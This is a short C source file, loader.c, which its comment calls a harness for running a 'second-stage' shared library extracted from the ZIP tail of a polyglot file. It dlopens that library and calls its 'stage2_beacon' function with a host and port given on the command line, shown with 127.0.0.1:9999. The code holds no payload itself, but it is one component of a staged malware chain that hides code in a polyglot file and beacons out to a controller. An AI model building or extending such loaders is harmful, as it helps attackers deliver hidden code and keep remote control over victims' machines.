/*
 * loader.c — host-side harness: shows how the second-stage .so is invoked
 * once it has been extracted from the ZIP tail of the polyglot file.
 *
 *   ./loader libstage_x86_64.so 127.0.0.1 9999
 */
#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s <stage2.so> <host> <port>\n", argv[0]);
        return 2;
    }
    void *h = dlopen(argv[1], RTLD_NOW);
    if (!h) { fprintf(stderr, "dlopen: %s\n", dlerror()); return 1; }
    int (*beacon)(const char *, unsigned short) =
        (int (*)(const char *, unsigned short))dlsym(h, "stage2_beacon");
    if (!beacon) { fprintf(stderr, "dlsym: %s\n", dlerror()); return 1; }
    int rc = beacon(argv[2], (unsigned short)atoi(argv[3]));
    printf("stage2_beacon returned %d\n", rc);
    dlclose(h);
    return 0;
}
